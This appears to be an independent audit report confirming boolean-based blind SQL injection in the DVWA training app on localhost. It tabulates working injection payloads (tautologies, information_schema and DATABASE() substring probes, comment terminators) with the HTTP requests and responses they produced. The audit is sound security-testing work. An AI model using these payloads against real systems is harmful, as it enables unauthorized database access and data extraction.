# H8 Independent Audit — Blind SQL Injection

**Hypothesis:** The user-ID lookup at `vulnerabilities/sqli_blind/` uses the `id` parameter in a SQL query and only returns boolean success/failure, enabling blind SQL injection.  
**Class:** sqli-blind  
**Location:** `vulnerabilities/sqli_blind/`  
**Auditor method:** independent live reproduction (no verifier evidence consulted)  
**Target:** `http://localhost:4280`  
**Auth:** `admin` / `password`; session cookie + `security=low`

## Setup

1. GET `/login.php`, extract CSRF `user_token`.
2. POST login as `admin`/`password` with token → redirect to `index.php`.
3. Confirmed session: "You have logged in as 'admin'", security level **low**.
4. Page under test: GET `/vulnerabilities/sqli_blind/` — form is GET with parameters `id` and `Submit`.

## Success criterion (auditor-defined)

Blind boolean SQLi is confirmed only if:

1. Legitimate lookups return a **binary** channel (exists vs missing), without dumping row fields.
2. Attacker-controlled SQL **boolean predicates** injected via `id` reliably flip that channel.

DVWA’s blind page uses HTTP status as part of the channel: **200** + “User ID exists…” vs **404** + “User ID is MISSING…”.

## Independent probes

| Label | Payload (`id`) | HTTP | Signal |
|-------|----------------|------|--------|
| A | `1` | 200 | EXISTS |
| B | `99999` | 404 | MISSING |
| C | `2` | 200 | EXISTS |
| D | `1' AND '1'='1` | 200 | EXISTS |
| E | `1' AND '1'='2` | 404 | MISSING |
| F | `999' OR '1'='1` | 200 | EXISTS (non-existent id forced true) |
| G | `1' AND '0'='1` | 404 | MISSING |
| H | `1' AND (SELECT COUNT(*) FROM information_schema.schemata)>0 AND 'a'='a` | 200 | EXISTS |
| I | `1' AND (SELECT COUNT(*) FROM information_schema.schemata)>999999 AND 'a'='a` | 404 | MISSING |
| J | `1' AND ASCII(SUBSTRING(DATABASE(),1,1))>0 AND 'x'='x` | 200 | EXISTS |
| K | `1' AND ASCII(SUBSTRING(DATABASE(),1,1))>255 AND 'x'='x` | 404 | MISSING |
| L | `1'-- -` | 200 | EXISTS |
| M | `99999'-- -` | 404 | MISSING |

### Representative requests (curl-equivalent)

```http
GET /vulnerabilities/sqli_blind/?id=1%27+AND+%271%27%3D%271&Submit=Submit HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

→ **200**, body contains: `User ID exists in the database.`  
(No firstname/surname or other row dump in the vulnerable area.)

```http
GET /vulnerabilities/sqli_blind/?id=1%27+AND+%271%27%3D%272&Submit=Submit HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

→ **404**, body contains: `User ID is MISSING from the database.`

```http
GET /vulnerabilities/sqli_blind/?id=999%27+OR+%271%27%3D%271&Submit=Submit HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

→ **200** EXISTS — injection makes a non-matching base id evaluate true via `OR '1'='1`.

## Pairwise differentials

| Pair | Result |
|------|--------|
| Baseline valid vs invalid id | PASS (TRUE vs FALSE) |
| `1' AND '1'='1` vs `1' AND '1'='2` | PASS |
| `999' OR '1'='1` vs bare `99999` | PASS |
| information_schema count >0 vs >999999 | PASS |
| ASCII(SUBSTRING(DATABASE(),1,1)) >0 vs >255 | PASS |

**5/5** auditor-defined boolean pairs passed.

## Conclusion

**audited-confirmed.** The `id` parameter at `/vulnerabilities/sqli_blind/` is injectable in a string SQL context. Responses are strictly boolean (exists/missing + 200/404). Injected predicates (including subqueries against `information_schema` and `DATABASE()`) control that channel, which is classic boolean-based blind SQL injection.

## Notes

- Numeric-style payloads without breaking the quote (e.g. `1 AND 1=2`) do **not** flip the channel under low-security string quoting; MySQL type coercion keeps the leading digit. String-context break (`1' AND ...`) is the working injection shape observed here.
- Verifier evidence file was not read; all payloads and criteria were constructed independently from the hypothesis statement alone.
